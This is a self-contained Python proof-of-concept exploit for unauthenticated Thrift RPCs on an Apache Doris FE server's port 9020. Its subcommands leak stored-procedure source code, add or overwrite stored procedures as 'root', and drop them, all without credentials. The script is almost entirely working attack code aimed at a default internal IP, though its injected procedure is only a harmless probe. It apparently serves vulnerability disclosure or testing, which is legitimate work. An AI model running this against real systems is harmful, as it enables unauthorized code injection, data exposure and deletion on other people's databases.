#!/usr/bin/env python3
"""Self-contained PoC for unauthenticated Doris FE 9020 PL/SQL Thrift RPCs.

Uses only Python stdlib; speaks raw Thrift binary protocol (unframed), no auth.

Examples:
  python3 plsql_unauth_poc.py routines --host 10.215.124.77 --port 9020
  python3 plsql_unauth_poc.py add --host 10.215.124.77 --port 9020 \
      --db-id 1788404244947 --name r4proc513675 \
      --source "CREATE PROCEDURE r4proc513675() BEGIN SELECT 'R4_D4_3_PROBE'; END"
  python3 plsql_unauth_poc.py drop --host 10.215.124.77 --port 9020 \
      --db-id 1788404244947 --name r4proc513675
"""
import argparse
import socket
import struct
import sys

T_STOP = 0
T_BOOL = 2
T_BYTE = 3
T_DOUBLE = 4
T_I16 = 6
T_I32 = 8
T_I64 = 10
T_STRING = 11
T_STRUCT = 12
T_MAP = 13
T_SET = 14
T_LIST = 15

VERSION_1 = 0x80010000
CALL = 1
REPLY = 2
EXCEPTION = 3


def enc_string(value):
    if isinstance(value, str):
        value = value.encode("utf-8")
    return struct.pack(">i", len(value)) + value


def enc_i32(value):
    return struct.pack(">i", value)


def enc_i64(value):
    return struct.pack(">q", value)


def enc_bool(value):
    return b"\x01" if value else b"\x00"


def field(fid, ftype, payload):
    return struct.pack(">bh", ftype, fid) + payload


def enc_struct(fields):
    return b"".join(fields) + b"\x00"


class Reader:
    def __init__(self, sock):
        self.sock = sock
        self.buf = bytearray()

    def take(self, n):
        while len(self.buf) < n:
            chunk = self.sock.recv(max(4096, n - len(self.buf)))
            if not chunk:
                raise EOFError("connection closed while reading")
            self.buf.extend(chunk)
        out = bytes(self.buf[:n])
        del self.buf[:n]
        return out

    def u8(self):
        return self.take(1)[0]

    def i16(self):
        return struct.unpack(">h", self.take(2))[0]

    def i32(self):
        return struct.unpack(">i", self.take(4))[0]

    def i64(self):
        return struct.unpack(">q", self.take(8))[0]

    def double(self):
        return struct.unpack(">d", self.take(8))[0]

    def string(self):
        n = self.i32()
        if n < 0 or n > 64 * 1024 * 1024:
            raise ValueError("invalid string length: %d" % n)
        return self.take(n)

    def value(self, ftype):
        if ftype == T_BOOL:
            return self.u8() != 0
        if ftype == T_BYTE:
            return struct.unpack(">b", self.take(1))[0]
        if ftype == T_I16:
            return self.i16()
        if ftype == T_I32:
            return self.i32()
        if ftype == T_I64:
            return self.i64()
        if ftype == T_DOUBLE:
            return self.double()
        if ftype == T_STRING:
            return self.string()
        if ftype == T_STRUCT:
            return self.fields()
        if ftype == T_LIST or ftype == T_SET:
            etype = self.u8()
            size = self.i32()
            return [self.value(etype) for _ in range(size)]
        if ftype == T_MAP:
            ktype, vtype = self.u8(), self.u8()
            size = self.i32()
            return [(self.value(ktype), self.value(vtype)) for _ in range(size)]
        raise ValueError("unsupported Thrift type: %d" % ftype)

    def fields(self):
        out = {}
        while True:
            ftype = self.u8()
            if ftype == T_STOP:
                return out
            fid = self.i16()
            out[fid] = (ftype, self.value(ftype))


def send_call(sock, method, seq, arg_struct):
    header = (
        struct.pack(">I", VERSION_1 | CALL)
        + enc_string(method)
        + enc_i32(seq)
    )
    sock.sendall(header + arg_struct)


def read_message(sock):
    r = Reader(sock)
    first = r.i32()
    if first < 0:
        mtype = first & 0xFF
        name = r.string().decode("utf-8", "replace")
        seq = r.i32()
    else:
        name = r.take(first).decode("utf-8", "replace")
        mtype = r.u8()
        seq = r.i32()
    payload = r.fields()
    return mtype, name, seq, payload


def rpc(host, port, method, arg_struct, timeout=20.0):
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        send_call(sock, method, 1, arg_struct)
        return read_message(sock)


def dec(value):
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    return value


def status_of(status_field):
    if not isinstance(status_field, dict):
        return status_field
    code = status_field.get(1, (None, None))[1]
    msgs = [dec(m) for m in (status_field.get(2, (None, []))[1] or [])]
    return {"status_code": code, "error_msgs": msgs}


def decode_cell(cell):
    if not isinstance(cell, dict):
        return dec(cell)
    if 5 in cell:
        return dec(cell[5][1])
    if 3 in cell:
        return cell[3][1]
    if 2 in cell:
        return cell[2][1]
    if 4 in cell:
        return cell[4][1]
    if 1 in cell:
        return cell[1][1]
    if 6 in cell:
        return None
    return repr(cell)


def schema_request(with_user=True):
    params = [
        field(3, T_BOOL, enc_bool(False)),       # replay_to_other_fe
        field(6, T_STRING, enc_string("UTC")),   # time_zone
    ]
    if with_user:
        user_indent = enc_struct([
            field(1, T_STRING, enc_string("root")),
            field(2, T_STRING, enc_string("%")),
            field(3, T_BOOL, enc_bool(False)),
        ])
        params.append(field(2, T_STRUCT, user_indent))
    req = enc_struct([
        field(2, T_I32, enc_i32(4)),             # ROUTINES_INFO = 4
        field(4, T_STRUCT, enc_struct(params)),
    ])
    return enc_struct([field(1, T_STRUCT, req)])


def do_routines(args):
    mtype, name, seq, payload = rpc(args.host, args.port, "fetchSchemaTableData",
                                    schema_request(), args.timeout)
    print("== fetchSchemaTableData(ROUTINES_INFO) method=%s type=%s seq=%s ==" %
          (name, mtype, seq))
    if mtype == EXCEPTION:
        print("TApplicationException=%r" % (payload,))
        return 1
    result = payload.get(0, (None, None))[1]
    status = status_of(result.get(1, (None, None))[1])
    rows = result.get(2, (None, []))[1] or []
    print("status=%r rows=%d" % (status, len(rows)))
    for i, row in enumerate(rows):
        cells = row.get(1, (None, []))[1] or []
        vals = [decode_cell(c) for c in cells]
        # ROUTINES_INFO columns: SPECIFIC_NAME, CATALOG, SCHEMA, NAME, TYPE, DTD,
        # ROUTINE_BODY/ROUTINE_DEFINITION (source starts at index 6)
        if args.name and len(vals) > 0 and vals[0] != args.name and vals[3] != args.name:
            continue
        print("row[%d]=%r" % (i, vals))
    return 0


def do_add(args):
    proc = enc_struct([
        field(1, T_STRING, enc_string(args.name)),
        field(2, T_I64, enc_i64(args.catalog_id)),
        field(3, T_I64, enc_i64(args.db_id)),
        field(4, T_STRING, enc_string(args.package_name)),
        field(5, T_STRING, enc_string(args.owner)),
        field(6, T_STRING, enc_string(args.source)),
        field(7, T_STRING, enc_string(args.create_time)),
        field(8, T_STRING, enc_string(args.modify_time)),
    ])
    req = enc_struct([
        field(1, T_STRUCT, proc),
        field(2, T_BOOL, enc_bool(args.force)),
    ])
    args_struct = enc_struct([field(1, T_STRUCT, req)])
    mtype, name, seq, payload = rpc(args.host, args.port, "addPlsqlStoredProcedure",
                                    args_struct, args.timeout)
    print("== addPlsqlStoredProcedure method=%s type=%s seq=%s ==" %
          (name, mtype, seq))
    if mtype == EXCEPTION:
        print("TApplicationException=%r" % (payload,))
        return 1
    result = payload.get(0, (None, None))[1]
    status = status_of(result.get(1, (None, None))[1])
    print("status=%r" % (status,))
    return 0 if status.get("status_code") == 0 else 1


def do_drop(args):
    key = enc_struct([
        field(1, T_STRING, enc_string(args.name)),
        field(2, T_I64, enc_i64(args.catalog_id)),
        field(3, T_I64, enc_i64(args.db_id)),
    ])
    req = enc_struct([field(1, T_STRUCT, key)])
    args_struct = enc_struct([field(1, T_STRUCT, req)])
    mtype, name, seq, payload = rpc(args.host, args.port, "dropPlsqlStoredProcedure",
                                    args_struct, args.timeout)
    print("== dropPlsqlStoredProcedure method=%s type=%s seq=%s ==" %
          (name, mtype, seq))
    if mtype == EXCEPTION:
        print("TApplicationException=%r" % (payload,))
        return 1
    result = payload.get(0, (None, None))[1]
    status = status_of(result.get(1, (None, None))[1])
    print("status=%r" % (status,))
    return 0 if status.get("status_code") == 0 else 1


def main():
    ap = argparse.ArgumentParser(description="Unauthenticated Doris FE 9020 PL/SQL Thrift PoC")
    ap.add_argument("--host", default="10.215.124.77")
    ap.add_argument("--port", type=int, default=9020)
    ap.add_argument("--timeout", type=float, default=10.0)
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("routines", help="fetch ROUTINES_INFO (source leak)")
    p.add_argument("--name", default="", help="filter by procedure name")
    p.set_defaults(func=do_routines)

    p = sub.add_parser("add", help="unauth add/overwrite stored procedure")
    p.add_argument("--db-id", type=int, required=True)
    p.add_argument("--catalog-id", type=int, default=0)
    p.add_argument("--name", default="r4proc513675")
    p.add_argument("--package-name", default="")
    p.add_argument("--owner", default="root")
    p.add_argument("--source", default="CREATE PROCEDURE r4proc513675() BEGIN SELECT 'R4_D4_3_PROBE'; END")
    p.add_argument("--create-time", default="2026-12-30 00:00:00")
    p.add_argument("--modify-time", default="2026-12-30 00:00:00")
    p.add_argument("--force", dest="force", action="store_true", default=True)
    p.add_argument("--no-force", dest="force", action="store_false")
    p.set_defaults(func=do_add)

    p = sub.add_parser("drop", help="unauth drop stored procedure")
    p.add_argument("--db-id", type=int, required=True)
    p.add_argument("--catalog-id", type=int, default=0)
    p.add_argument("--name", default="r4proc513675")
    p.set_defaults(func=do_drop)

    args = ap.parse_args()
    try:
        return args.func(args)
    except Exception as exc:
        print("ERROR: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
